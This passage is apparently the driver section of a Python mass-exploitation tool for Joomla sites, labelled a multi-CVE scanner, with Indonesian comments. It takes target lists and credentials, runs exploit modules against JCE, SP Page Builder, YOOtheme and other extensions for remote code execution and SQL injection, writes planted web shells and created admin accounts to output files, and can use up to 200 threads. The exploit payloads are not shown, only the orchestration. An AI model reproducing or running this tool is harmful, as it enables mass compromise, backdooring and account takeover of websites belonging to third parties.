    mods = _resolve_modules(_ask("Modules (all / ext / jce,k2,...)", "all", n=4))

    print(f"  {G}✔ {W}{n} targets{W}  ·  {W}{threads} threads{W}  ·  "
          f"{W}{timeout}s timeout{W}  ·  {W}{len(mods)} modules{W}")
    if _ask("Start scan", "Y").lower() not in ("y", "yes"):
        print("  aborted.")
        return 0

    global _TIMEOUT
    _TIMEOUT = timeout

    _ensure_outdir()
    cfg = {
        'proxy': None, 'chk_ver': False,
        'out_jce': _out_path('jce-shells.txt'),
        'out_sppb': _out_path('sppb-shells.txt'),
        'out_splms': _out_path('splms-shells.txt'),
        'out_pbck': _out_path('pbck-shells.txt'),
        'out_yootheme': _out_path('yootheme-shells.txt'),
        'out_good': _out_path('good.txt'),
        'out_shell': _out_path('Shell.txt'),
        'admin_out': _out_path('joomla-admin.txt'),
        'try_privesc': True,
        'yt_full2': False,
        'modules': mods,
    }

    workers = min(threads, 200)
    print(f"  {C}▸ scan{W}  {workers} workers  ·  {timeout}s timeout  ·  "
          f"{os.path.abspath(_OUTPUT_DIR)}/")
    print()
    try:
        run_list(path, threads, cfg)
    except KeyboardInterrupt:
        sprint(f'\n{Y}[!] Aborted{W}')
    return 0


def main():
    global _TIMEOUT
    argv = sys.argv[1:]
    # tanpa argumen -> mode interaktif (banner hanya sekali, di interactive())
    if not argv:
        clear_screen()
        print_banner()
        try:
            return interactive()
        except KeyboardInterrupt:
            sprint(f'\n{Y}[!] Aborted{W}')
            return 0

    clear_screen()
    print_banner()
    ap = argparse.ArgumentParser(
        description='Joomla Multi-CVE Scanner - JCE/SPPB/SPLMS/PBCK/BAFORMS/JCTABLES/CHRONOFORMS',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=(
            'Format target:\n'
            '  domain.com\n'
            '  https://domain.com\n'
            '  domain.com/path:user:pass\n'
            '  https://domain.com|user|pass\n\n'
            'Modules:\n'
            '  all    — jalankan semua (default)\n'
            '  jce    — CVE-2026-48907 JCE RCE\n'
            '  sppb   — CVE-2026-48908 SP Page Builder RCE\n'
            '  splms  — CVE-2026-48909 SP LMS Object Injection\n'
            '  pbck   — CVE-2026-56290 Page Builder CK Upload -> RCE\n'
            '  baforms— CVE-2026-56291 Balbooa Forms Upload -> RCE\n'
            '  jctables— CVE-2026-76570 JCTables SQLi -> Super Admin\n'
            '  chronoforms— CVE-2026-133336 ChronoForms Upload -> RCE\n'
            '  yootheme— CVE-2026-102785 YOOtheme Pro signed-cache -> RCE\n'
            '  ext    — semua ekstensi unauth (upload shell + SQLi -> admin)\n'
            '  <nama> — satu ekstensi: k2, kunena, virtuemart, dropfiles,\n'
            '           rsform, widgetkit, smartslider3, breezingforms, quix,\n'
            '           convertforms, jevents, phocadownload, hikashop,\n'
            '           j2store, communitybuilder, eventsbooking, jchoptimize,\n'
            '           jsitemap (18 total).\n'
        )
    )
    grp = ap.add_mutually_exclusive_group(required=False)
    grp.add_argument('-u', '--url',  help='Single target')
    grp.add_argument('-l', '--list', metavar='FILE', help='File list / stdin')
    ap.add_argument('-i', '--interactive', action='store_true',
                    help='menu interaktif (default kalau tanpa argumen)')

    ap.add_argument('-t',   '--threads',      type=int, default=10)
    ap.add_argument('-T',   '--timeout',      type=int, default=30)
    ap.add_argument('-o',   '--output',       default='jce-shells.txt',   help='Output JCE shells')
    ap.add_argument('-os',  '--output-sppb',  default='sppb-shells.txt',  help='Output SPPB shells')
    ap.add_argument('-ol',  '--output-splms', default='splms-shells.txt', help='Output SPLMS shells')
    ap.add_argument('-op',  '--output-pbck',  default='pbck-shells.txt',  help='Output PBCK shells')
    ap.add_argument('-ao',  '--admin-output', default='joomla-admin.txt')
    ap.add_argument('-m',   '--module',       default='all',
                    help='Module: all, ext, yootheme, jce, sppb, splms, pbck, baforms, '
                         'jctables, chronoforms — atau nama ekstensi (k2, virtuemart, '
                         'kunena, ^ekstensi lain). Contoh: -m jce,k2,ext')
    ap.add_argument('--no-privesc',   action='store_true')
    ap.add_argument('--check-version',action='store_true')
    ap.add_argument('--sppb-alfa',    action='store_true', help='Use SHELL_ALFA loader for SPPB (single URL only)')
    ap.add_argument('--yootheme-full2', action='store_true',
                    help='YOOtheme module: full arsenal (all write vectors + WAF profiles + uploader)')
    ap.add_argument('--proxy',        default=None)
    args = ap.parse_args()

    # tanpa -u/-l dan tanpa pipe: menu interaktif
    if not args.url and not args.list:
        # reachable only via -i or a bare pipe; the banner is already drawn
        try:
            return interactive()
        except KeyboardInterrupt:
            sprint(f'\n{Y}[!] Aborted{W}')
            return 0

    _TIMEOUT = args.timeout

    raw_mods = [m.strip().lower() for m in args.module.split(',')]
    known = {'yootheme', 'jce', 'sppb', 'splms', 'pbck', 'baforms', 'jctables',
             'chronoforms'}
    if 'all' in raw_mods:
        modules = set(known) | {f'ext:{n}' for n in EXT_MODULES}
    else:
        modules = set()
        for m in raw_mods:
            if m in known:
                modules.add(m)
            elif m == 'ext':
                modules |= {f'ext:{n}' for n in EXT_MODULES}
            elif m in EXT_MODULES:
                modules.add(f'ext:{m}')
        if not modules:
            ap.error('--module tidak dikenal. pakai: all, ext, '
                     + ', '.join(sorted(known)[:4]) + ', ... atau nama ekstensi')

    _ensure_outdir()
    cfg = {
        'proxy':       args.proxy,
        'chk_ver':     args.check_version,
        'out_jce':     _out_path(args.output),
        'out_sppb':    _out_path(args.output_sppb),
        'out_splms':   _out_path(args.output_splms),
        'out_pbck':    _out_path(args.output_pbck),
        'out_yootheme': _out_path('yootheme-shells.txt'),
        'out_good':    _out_path('good.txt'),
        'out_shell':   _out_path('Shell.txt'),
        'admin_out':   _out_path(args.admin_output),
        'try_privesc': not args.no_privesc,
        'yt_full2':    args.yootheme_full2,
        'modules':     modules,
    }

    if args.list:
        try:
            run_list(args.list, args.threads, cfg)
        except KeyboardInterrupt:
            sprint(f'\n{Y}[!] Aborted{W}')
            sys.exit(0)
        return

    url, user, passwd = parse_target(args.url)
    if not url:
        sprint(f'{R}[-] URL tidak valid{W}')
        sys.exit(1)

    out_jce   = cfg['out_jce']
    out_sppb  = cfg['out_sppb']
    out_splms = cfg['out_splms']
    out_pbck  = cfg['out_pbck']
    out_good  = cfg['out_good']
    out_shell = cfg['out_shell']

    sprint(f'[*] Output dir: {os.path.abspath(_OUTPUT_DIR)}')

    try:
        if user and passwd:
            sprint(f'[*] Checking credentials: {user}:{passwd}')
            cred_ok, version, cred_shell = check_credentials(url, user, passwd, proxy=args.proxy)
            if cred_ok:
                safe_write(out_good, f'{_admin_url(url)}|{user}|{passwd}')
                sprint(f'{G}[+] Valid credentials [{version}] {url} | {user}:{passwd}{W}')
                if cred_shell:
                    safe_write(out_shell, cred_shell)
                    sprint(f'{G}[+] Shell injected: {cred_shell}{W}')
            else:
                sprint(f'{R}[-] Bad credentials{W}')

        res = exploit_single(
            url, proxy=args.proxy, chk_ver=args.check_version,
            admin_out=cfg['admin_out'],
            try_privesc=not args.no_privesc,
            modules=modules,
            use_alfa=args.sppb_alfa,
            yt_full2=args.yootheme_full2,
        )

        jce_ok, jce_shell   = res['jce']
        yt_ok, yt_shell     = res.get('yootheme', (False, None))
        sppb_ok, sppb_shell = res['sppb']
        splms_ok, splms_shell = res['splms']
        pbck_ok, pbck_shell = res['pbck']
        baf_ok, baf_shell = res.get('baforms', (False, None))
        jct_ok, jct_detail = res.get('jctables', (False, None))
        cf_ok, cf_shell = res.get('chronoforms', (False, None))

        if jce_ok and jce_shell:
            safe_write(out_jce, jce_shell)
        if yt_ok and yt_shell:
            safe_write(cfg['out_yootheme'], yt_shell)
            sprint(f'{G}[+] [YOOTHEME] {yt_shell}{W}')
        if sppb_ok and sppb_shell:
            safe_write(out_sppb, sppb_shell)
        if splms_ok and splms_shell:
            safe_write(out_splms, splms_shell)
        if pbck_ok and pbck_shell:
            safe_write(out_pbck, pbck_shell)
        if cf_ok and cf_shell:
            safe_write('chronoforms-shells.txt', cf_shell)
            sprint(f'{G}[+] [CHRONOFORMS] {cf_shell}{W}')
        if jct_ok and jct_detail:
            safe_write('joomla-superadmin.txt', jct_detail)
            sprint(f'{G}[+] [JCTABLES] {jct_detail}{W}')
        if baf_ok and baf_shell:
            safe_write(out_pbck.replace('pbck', 'baforms'), baf_shell)
            sprint(f'{G}[+] [BAFORMS] {baf_shell}{W}')

        if res['adm_user']:
            sprint(f'{G}[+] Admin created: {res["adm_user"]}:{res["adm_pass"]}{W}')

        any_ok = (yt_ok or jce_ok or sppb_ok or splms_ok or pbck_ok or baf_ok
                  or jct_ok or cf_ok or bool(res['adm_user']))
        sys.exit(0 if any_ok else 1)
    except KeyboardInterrupt:
        sprint(f'\n{Y}[!] Aborted{W}')
        sys.exit(0)


if __name__ == '__main__':
    main()
